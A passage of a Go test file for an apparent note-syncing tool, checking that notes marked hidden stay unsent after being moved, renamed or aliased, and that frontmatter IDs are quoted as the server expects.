	e.move("leia.md", "outra.md")
	e.put("leia.md", "texto meu\n")
	e.s.RefreshMarks(true)
	e.move("leia.md", "meu.md")
	if !hiddenText(t, e, "outra.md") || hiddenText(t, e, "meu.md") {
		t.Fatal("the wrong file is refused")
	}
}

func TestHiddenTextOfACanvas(t *testing.T) {
	const empty, full = `{"nodes":[],"edges":[]}`, `{"nodes":[{"id":"a","type":"text","text":"x","x":0,"y":0,"width":9,"height":9}],"edges":[]}`
	e := newPushEnv(t)
	e.s.Cache.Unsynced = map[string]UnsyncedNote{"a.canvas": {Reason: UnsyncedHidden, Hashes: []string{BodyHash(empty), BodyHash(full)}}}
	e.put("vazio.canvas", empty)
	e.put("cheio.canvas", full)
	if hiddenText(t, e, "vazio.canvas") || !hiddenText(t, e, "cheio.canvas") {
		t.Fatal("empty refused, or full sent")
	}
}

// The note is hidden even when its base cannot be deleted.
func TestHiddenTextWhenTheBaseCannotBeDeleted(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("leia", "leia.md", "segredo")
	e.put("leia.md", "segredo\n")
	snap, err := e.cl.GetNoteSnapshot(context.Background(), "v1", "leia")
	if err != nil {
		t.Fatal(err)
	}
	if err := e.s.Record("leia", e.path("leia.md"), snap); err != nil {
		t.Fatal(err)
	}
	e.srv.RemoveNote("leia", "hidden", "")
	e.move("leia.md", "outra.md")
	f := e.s.Bases.file("leia") // a folder with a file in it: root cannot remove it either
	if err := errors.Join(os.Remove(f), os.MkdirAll(filepath.Join(f, "x"), 0o755)); err != nil {
		t.Fatal(err)
	}
	if !hiddenText(t, e, "outra.md") {
		t.Fatal("sent")
	}
}

func TestRewrittenIDIsQuotedAsTheServerDoes(t *testing.T) {
	e := newPushEnv(t)
	e.put("a.md", "---\nid: a # nota\n---\n\num\n")
	if ok, err := rewriteFrontmatterID(e.path("a.md"), "a", "2026-12-22"); !ok || err != nil {
		t.Fatal(ok, err)
	}
	if e.file("a.md") != "---\nid: \"2026-12-22\" # nota\n---\n\num\n" || e.read("a.md").ID != "2026-12-22" {
		t.Fatal(e.file("a.md"))
	}
	for id, want := range map[string]string{"n0op": "n0op", "no": `"no"`, "12": `"12"`, "a b": `"a b"`} {
		if got := filesystem.YAMLID(id); got != want {
			t.Errorf("%s: %s", id, got)
		}
	}
}

// A note hidden after its file was moved: the mark stays while an old id may
// still name it.
func TestHiddenNoteWithAnOldIDKeepsItsMark(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("n0op", "novo.md", "um")
	e.catchUp()
	e.s.Alias("meu", "n0op")
	e.remove("novo.md")
	e.put("outro.md", "---\nid: meu\n---\n\noutro texto\n")
	if err := e.s.stopHidden("n0op", "", &MirrorStats{}); err != nil {
		t.Fatal(err)
	}
	if id := e.s.idOf(e.path("outro.md"), e.read("outro.md")); !e.s.IsUnsynced(id) {
		t.Fatalf("id %q would be sent", id)
	}
}
